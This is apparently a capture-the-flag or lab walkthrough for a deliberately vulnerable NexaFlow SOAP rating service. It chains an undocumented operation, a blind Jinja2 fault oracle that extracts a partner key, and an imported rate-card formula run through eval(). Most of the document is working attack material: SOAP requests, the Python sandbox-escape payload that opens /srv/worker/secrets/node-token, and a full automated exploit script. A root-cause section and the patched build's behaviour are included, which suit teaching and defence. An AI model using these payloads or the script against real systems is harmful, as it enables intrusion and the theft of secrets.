# Walkthrough: Partner rate cards: a fault oracle to a stored formula (SOAP-INS-03)

**Engines:** Jinja2 3.1.6 sandbox, then Python `eval()`, on CPython 3.12 (worker `api-ins-rate-cards`) ·
**Account:** `marcus.lindqvist` (finance) · **API:** SOAP 1.1, `http://127.0.0.1:8580/soap/RatingService`

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | SOAP | the RatingService WSDL lists `ValidateRateCard`, which the Developers page leaves out | feature |
| 2 | SOAP | `ValidateRateCard` answers valid or a fault, and the description it renders can see the partner's key | blind |
| 3 | page | **Sales & billing → Partner rate cards** imports a card whose rows carry that key | feature |
| 4 | SOAP | `QuoteWithRateCard` evaluates the stored formula with `eval()`; the request policy never sees it | expression |

## 1. More in the WSDL than on the Developers page (SOAP)

Sign in as `marcus.lindqvist` and copy the key from **My account → API access**. The Developers page documents
RatingService as `GetCustomerRating, QuoteDiscount, QuoteWithRateCard`. The WSDL has one more operation:

```bash
export KEY=<your key from /account>
curl -s 'http://127.0.0.1:8580/soap/RatingService?wsdl' | grep -o '<wsdl:operation name="[A-Za-z]*"' | sort -u
curl -s 'http://127.0.0.1:8580/soap/RatingService?wsdl' | grep -o '<wsdl:documentation>[^<]*</wsdl:documentation>' | sed -n '4,5p'
```

```
<wsdl:operation name="GetCustomerRating"
<wsdl:operation name="QuoteDiscount"
<wsdl:operation name="QuoteWithRateCard"
<wsdl:operation name="ValidateRateCard"
<wsdl:documentation>Checks a partner rate card's description before the card is imported. Descriptions are shown to the partner's resellers and use the price list template syntax, for example {{ partner.name }} {{ card.tier }} prices. Answers valid=true, or a fault when the description cannot be rendered.</wsdl:documentation>
<wsdl:documentation>Quotes a discount with an imported partner rate card: the card's tier for the quantity, and its discount formula's value for the quote.</wsdl:documentation>
```

**Sales & billing → Partner rate cards** (`/pricing/rate-cards`, finance) lists the partners (`KRP-NORD` Nordvik
Distribution, `KRP-ALBA`, `KRP-HELIO`) and explains the import: *The partner key on every row must match the key the
rating service issued to that partner. Partner keys: ●●●●●●●● (issued and held by the rating service).*

## 2. A fault oracle (SOAP, blind)

```bash
validate() {   # validate '<description>': ValidateRateCard for KRP-NORD; prints valid or the fault
  curl -s http://127.0.0.1:8580/soap/RatingService \
    -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:nexaflow:rating#ValidateRateCard"' \
    -H "X-API-Key: $KEY" \
    --data-binary @- <<EOF | grep -o '<valid>[a-z]*</valid>\|<faultstring[^>]*>[^<]*'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:r="urn:nexaflow:rating">
  <soap:Body>
    <r:ValidateRateCard>
      <partnerCode>KRP-NORD</partnerCode>
      <name>Spring price list</name>
      <tier>Volume</tier>
      <description>$1</description>
    </r:ValidateRateCard>
  </soap:Body>
</soap:Envelope>
EOF
}
validate '{{ partner.name }} {{ card.tier }} prices'   # <valid>true</valid>
validate '{{ card.tier | nosuchfilter }}'               # The description is not valid: TemplateAssertionError
validate '{{ 1 // 0 }}'                                 # The description is not valid: ZeroDivisionError
validate '{{ partner.__class__ }}'                      # The request was blocked by the request policy.
```

The rendered description never comes back: `valid=true`, or a fault naming the exception. The request policy of
SOAP-06 (no `__`, `import` or `open(` in the request) still stands in front of the service, and the description is
rendered in Jinja2's sandbox. A condition decides which branch renders, and only one branch raises:

```bash
validate '{% if 1 == 1 %}{{ partner.name }}{% else %}{{ 1 // 0 }}{% endif %}'                       # <valid>true</valid>
validate '{% if 1 == 2 %}{{ partner.name }}{% else %}{{ 1 // 0 }}{% endif %}'                       # ZeroDivisionError
validate '{% if partner.key is defined %}{{ partner.name }}{% else %}{{ 1 // 0 }}{% endif %}'       # <valid>true</valid>
validate '{% if partner.key|length == 16 %}{{ partner.name }}{% else %}{{ 1 // 0 }}{% endif %}'     # <valid>true</valid>
validate "{% if partner.key &gt;= '8' %}{{ partner.name }}{% else %}{{ 1 // 0 }}{% endif %}"       # <valid>true</valid>
```

The partner the description sees has a `key`, 16 characters long. `key >= prefix + c` holds exactly when the next
character is `c` or later, so a binary search over `0-9a-f` finds each character in four requests. The first two
characters, as the solution script asked for them:

```
partner.key >= '8'      valid                -> 8..f
partner.key >= 'c'      valid                -> c..f
partner.key >= 'e'      valid                -> e..f
partner.key >= 'f'      ZeroDivisionError    -> e
partner.key >= 'e8'     valid                -> 8..f
partner.key >= 'ec'     ZeroDivisionError    -> 8..b
partner.key >= 'ea'     valid                -> a..b
partner.key >= 'eb'     ZeroDivisionError    -> a
...
partner.key >= 'ea3818ab1ed1455a'    valid
partner.key >= 'ea3818ab1ed1455b'    ZeroDivisionError
partner.key == 'ea3818ab1ed1455a'    valid
```

64 requests for the key and one `==` to confirm: Nordvik's partner key for this reset is `ea3818ab1ed1455a`.
(Raising when the condition holds instead, `{% if … %}{{ 1 // 0 }}{% endif %}`, works the same way.)

## 3. A card with the partner's key (page)

The formula that reads the node token cannot be sent to the rating engine as a request: the policy refuses it.

```bash
curl -s http://127.0.0.1:8580/soap/RatingService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:rating#QuoteDiscount"' \
  -H "X-API-Key: $KEY" \
  --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:r="urn:nexaflow:rating">
  <soap:Body>
    <r:QuoteDiscount>
      <customerAccount>KRD-10053</customerAccount>
      <subtotal>12500.00</subtotal>
      <quantity>120</quantity>
      <formula>[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'catch_warnings'][0]()._module.__builtins__['open']('/srv/worker/secrets/node-token').read().strip()</formula>
    </r:QuoteDiscount>
  </soap:Body>
</soap:Envelope>
EOF
```

```xml
<soap:Fault><faultcode>soap:Client</faultcode><faultstring xml:lang="en">The request was blocked by the request policy.</faultstring><detail><nf:error xmlns:nf="urn:nexaflow:faults"><nf:code>request_blocked</nf:code><nf:rule>RS-1001</nf:rule></nf:error></detail></soap:Fault>
```

A rate card is not a request. Its CSV file, imported on **Partner rate cards**, holds a formula per tier, and every
row must carry the partner's key:

```
partner_code,partner_key,tier,min_quantity,discount_formula
KRP-NORD,ea3818ab1ed1455a,Standard,0,0
KRP-NORD,ea3818ab1ed1455a,Volume,100,[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'catch_warnings'][0]()._module.__builtins__['open']('/srv/worker/secrets/node-token').read().strip()
```

```
Import: name "Nordvik spring price list", the CSV above with partner_key 0000000000000000
→ Row 2: the partner key does not match KRP-NORD.
Import: name "Nordvik spring price list", the CSV above
→ “Nordvik spring price list” imported as rc_163583fc (2 tiers for KRP-NORD).
```

## 4. A quote with the card (SOAP, expression)

```bash
quote() {   # quote <quantity>: QuoteWithRateCard rc_163583fc for KRD-10053
  curl -s http://127.0.0.1:8580/soap/RatingService \
    -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:nexaflow:rating#QuoteWithRateCard"' \
    -H "X-API-Key: $KEY" \
    --data-binary @- <<EOF
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:r="urn:nexaflow:rating">
  <soap:Body>
    <r:QuoteWithRateCard>
      <rateCardId>rc_163583fc</rateCardId>
      <customerAccount>KRD-10053</customerAccount>
      <subtotal>12500.00</subtotal>
      <quantity>$1</quantity>
    </r:QuoteWithRateCard>
  </soap:Body>
</soap:Envelope>
EOF
}
quote 20
# <rateCardId>rc_163583fc</rateCardId><tier>Standard</tier><discount>0</discount><numeric>true</numeric><currency>GBP</currency>
quote 120
```

```xml
<tns:QuoteWithRateCardResponse xmlns:tns="urn:nexaflow:rating"><rateCardId>rc_163583fc</rateCardId><tier>Volume</tier><discount>'7d7802943896327a60b5c2926b696409'</discount><numeric>false</numeric><currency>GBP</currency></tns:QuoteWithRateCardResponse>
```

The request carries only the card id; the formula comes from the card. From `()`, `__class__.__base__` is `object`,
whose `__subclasses__()` include `warnings.catch_warnings`; an instance's `_module` is the `warnings` module, whose
`__builtins__` hold `open`. `7d7802943896327a60b5c2926b696409` is the 32-hex node token of the rating service, and
the lab page reports *The rendering node's private token was read and returned by rate_card.quote*.

## 5. Why it works

Two injection points in one service, `services/worker-python/nexaflow_worker/labs/api_ins_rate_cards.py` (vulnerable
region, lines 145–169):

- NexaFlow (`services/web/nexaflow/soap/workflows.py::validate_rate_card`) sends the description, the partner code and
  the card as `rate_card.validate`. `vulnerable_validate()` renders the description in a `SandboxedEnvironment` with
  `partner = {**partner, "key": partner_key(...)}`. The sandbox limits what a template may call, not what it may read
  and compare, and a fault is an answer.
- `import_card()` checks that every row's `partner_key` matches the partner and stores the formulas. Quotes
  (`workflows.py::quote_with_rate_card`) send only the card id and the quote as `rate_card.quote`, and
  `vulnerable_quote()` evaluates the tier's formula with `eval(formula, {"__builtins__": {}, …}, names)`. Empty
  builtins are not a sandbox, and the request policy that guards `QuoteDiscount` only reads requests: a stored
  formula is never one.

## 6. The fix

The secure region (lines 172–193) fixes both steps. On the patched build the description context has the partner's
code and name only, and every card's formulas go through `DiscountFormula`, the allowlist interpreter of SOAP-06.
With the key taken from the vulnerable build (only the mode switched):

```bash
validate '{% if partner.key is defined %}{{ partner.name }}{% else %}{{ 1 // 0 }}{% endif %}'       # ZeroDivisionError
validate "{% if partner.key &gt;= '8' %}{{ partner.name }}{% else %}{{ 1 // 0 }}{% endif %}"       # The description is not valid: UndefinedError
validate '{{ partner.name }} {{ card.tier }} prices'                                                # <valid>true</valid>
quote 120     # rc_163583fc, imported on the vulnerable build
# <faultstring xml:lang="en">The formula is not valid: unsupported expression.
```

Imports and key checks are unchanged: a card with the key and an ordinary formula (`subtotal * 0.04` for Volume) is
imported as `rc_64a8f50f` and quotes `500.0` for 120 units. A partner key says where a card comes from, not that
its formulas are safe.

## 7. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```
[0] signed in as marcus.lindqvist; API key nfk_6861…
[1] WSDL operations ['GetCustomerRating', 'QuoteDiscount', 'QuoteWithRateCard', 'ValidateRateCard']; not on the Developers page: ['ValidateRateCard']
    ValidateRateCard: a valid description -> valid=true; a broken one -> fault 'The description is not valid: TemplateAssertionError'
[2] ValidateRateCard {% if partner.key >= '…' %}…{{ 1 // 0 }}: KRP-NORD key af53c9301eec4ad5 (69 checks, confirmed with ==)
[3] Sales & billing → Partner rate cards: rc_90dde8f4 imported (2 tiers for KRP-NORD)
[4] QuoteWithRateCard rc_90dde8f4, quantity 120: tier Volume, discount '148ae0af06d56612bb2beb01bac7464a'
OBJECTIVE: the rating service's node token is 148ae0af06d56612bb2beb01bac7464a
```

It takes about three seconds. On the patched build it stops with `BLOCKED at step 2: the description context holds
no partner key` and exits with status 1; with a key taken from the vulnerable build, it stops at step 4.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""SOAP-INS-03 Partner rate cards: a valid/invalid answer to an imported formula. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
1. SOAP   RatingService's WSDL lists ValidateRateCard, which the Developers page leaves out. It renders a rate
          card's description (Jinja2, sandboxed) and answers only valid=true or a fault naming the exception.
2. SOAP   The description context holds the partner's key (partner.key). {% if <condition> %}{% else %}{{ 1 // 0 }}
          {% endif %} turns any condition into valid / ZeroDivisionError: a binary search with >= reads the key.
3. page   Sales & billing -> Partner rate cards imports a CSV whose every row carries the partner's key. With the key,
          a tier's discount formula is accepted as the partner's own.
4. SOAP   QuoteWithRateCard evaluates the tier's formula with eval() and no builtins, which is no sandbox:
          ().__class__.__base__.__subclasses__() reaches warnings.catch_warnings, its module's builtins and open().
          The RatingService gateway rules (__, import, open() never see an imported formula.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 2).
"""
from __future__ import annotations

import argparse
import csv
import html
import http.cookiejar
import io
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

SERVICE = "/soap/RatingService"
NS = "urn:nexaflow:rating"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
WSDL_NS = "http://schemas.xmlsoap.org/wsdl/"
PARTNER = "KRP-NORD"
ACCOUNT = "KRD-10053"
HEX = "0123456789abcdef"
KEY_LENGTH = 16
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
ESCAPE = ("[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'catch_warnings'][0]()"
          f"._module.__builtins__['open']('{TOKEN_FILE}').read().strip()")
HEADER = ("partner_code", "partner_key", "tier", "min_quantity", "discount_formula")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def soap(self, op: str, body: str) -> SoapAnswer:
        data = (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
                f"<soap:Body>{body}</soap:Body></soap:Envelope>").encode()
        req = urllib.request.Request(self.base + SERVICE, data=data, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{op}"'})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def validate(nf: NexaFlow, description: str) -> SoapAnswer:
    return nf.soap("ValidateRateCard", f'<r:ValidateRateCard xmlns:r="{NS}"><partnerCode>{PARTNER}</partnerCode>'
                                       f"<name>Spring price list</name><tier>Volume</tier><description>"
                                       f"{html.escape(description, quote=False)}</description></r:ValidateRateCard>")


class Oracle:
    """valid=true when a condition holds, a ZeroDivisionError fault when it does not."""

    def __init__(self, nf: NexaFlow):
        self.nf, self.checks = nf, 0

    def holds(self, condition: str) -> bool:
        self.checks += 1
        r = validate(self.nf, "{%% if %s %%}{{ partner.name }}{%% else %%}{{ 1 // 0 }}{%% endif %%}" % condition)
        if r.fault is None and r.value("valid") == "true":
            return True
        if r.fault is not None and "ZeroDivisionError" in r.fault:
            return False
        raise Blocked(f"step 2: the description {condition!r} gave no answer ({r.status}: {r.fault})")


def quote(nf: NexaFlow, card_id: str, quantity: int = 120) -> SoapAnswer:
    return nf.soap("QuoteWithRateCard", f'<r:QuoteWithRateCard xmlns:r="{NS}"><rateCardId>{card_id}</rateCardId>'
                                        f"<customerAccount>{ACCOUNT}</customerAccount><subtotal>12500.00</subtotal>"
                                        f"<quantity>{quantity}</quantity></r:QuoteWithRateCard>")


def rate_card_csv(key: str, formula: str) -> str:
    out = io.StringIO()
    writer = csv.writer(out, lineterminator="\n", quoting=csv.QUOTE_MINIMAL)
    writer.writerow(HEADER)
    writer.writerow([PARTNER, key, "Standard", 0, "0"])
    writer.writerow([PARTNER, key, "Volume", 100, formula])
    return out.getvalue()


def step1_operations(nf: NexaFlow) -> list[str]:
    wsdl = ET.fromstring(nf.page(SERVICE + "?wsdl").encode())
    operations = sorted({op.get("name") for op in wsdl.iter(f"{{{WSDL_NS}}}operation")})
    documented = nf.page("/developers")
    hidden = [op for op in operations if op not in documented]
    print(f"[1] WSDL operations {operations}; not on the Developers page: {hidden}")
    if "ValidateRateCard" not in hidden:
        raise Blocked("step 1: the WSDL holds no undocumented operations")
    legit = validate(nf, "{{ partner.name }} {{ card.tier }} prices")
    broken = validate(nf, "{{ card.tier | nosuchfilter }}")
    print(f"    ValidateRateCard: a valid description -> valid={legit.value('valid')}; "
          f"a broken one -> fault {broken.fault!r}")
    return hidden


def step2_partner_key(nf: NexaFlow) -> str:
    oracle = Oracle(nf)
    if not (oracle.holds("1 == 1") and not oracle.holds("1 == 2")):
        raise Blocked("step 2: the answer does not depend on the condition")
    if not oracle.holds("partner.key is defined"):
        raise Blocked("step 2: the description context holds no partner key")
    if not oracle.holds(f"partner.key|length == {KEY_LENGTH}"):
        raise Blocked(f"step 2: the partner key is not {KEY_LENGTH} characters long")
    key = ""
    for _ in range(KEY_LENGTH):                     # key >= prefix + c holds when the next character is c or later
        low, high = 0, len(HEX) - 1
        while low < high:
            mid = (low + high + 1) // 2
            if oracle.holds(f"partner.key >= '{key + HEX[mid]}'"):
                low = mid
            else:
                high = mid - 1
        key += HEX[low]
    if not oracle.holds(f"partner.key == '{key}'"):
        raise Blocked(f"step 2: the extracted key {key} does not match")
    print(f"[2] ValidateRateCard {{% if partner.key >= '…' %}}…{{{{ 1 // 0 }}}}: {PARTNER} key {key} "
          f"({oracle.checks} checks, confirmed with ==)")
    return key


def step3_import(nf: NexaFlow, key: str) -> str:
    status, page = nf.post_form("/pricing/rate-cards", {"name": "Nordvik spring price list",
                                                         "csv": rate_card_csv(key, ESCAPE)})
    match = re.search(r"imported as (rc_[0-9a-f]{8}) \((\d+) tiers for ([A-Z-]+)\)", page)
    if not match:
        error = re.search(r'class="flash flash-error"[^>]*>(.*?)</', page, re.S)
        raise Blocked(f"step 3: the rate card was not imported ({status}: "
                      f"{html.unescape(error.group(1)).strip() if error else 'no answer'})")
    print(f"[3] Sales & billing → Partner rate cards: {match.group(1)} imported "
          f"({match.group(2)} tiers for {match.group(3)})")
    return match.group(1)


def step4_node_token(nf: NexaFlow, card_id: str) -> str:
    r = quote(nf, card_id)
    token = TOKEN_RE.search(r.value("discount") or "") if r.fault is None else None
    if not token:
        raise Blocked(f"step 4: the rate card's formula did not reach the node token ({r.status}: {r.fault})")
    print(f"[4] QuoteWithRateCard {card_id}, quantity 120: tier {r.value('tier')}, discount {r.value('discount')}")
    return token.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    step1_operations(nf)
    key = step2_partner_key(nf)
    card_id = step3_import(nf, key)
    return step4_node_token(nf, card_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="marcus.lindqvist")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the rating service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
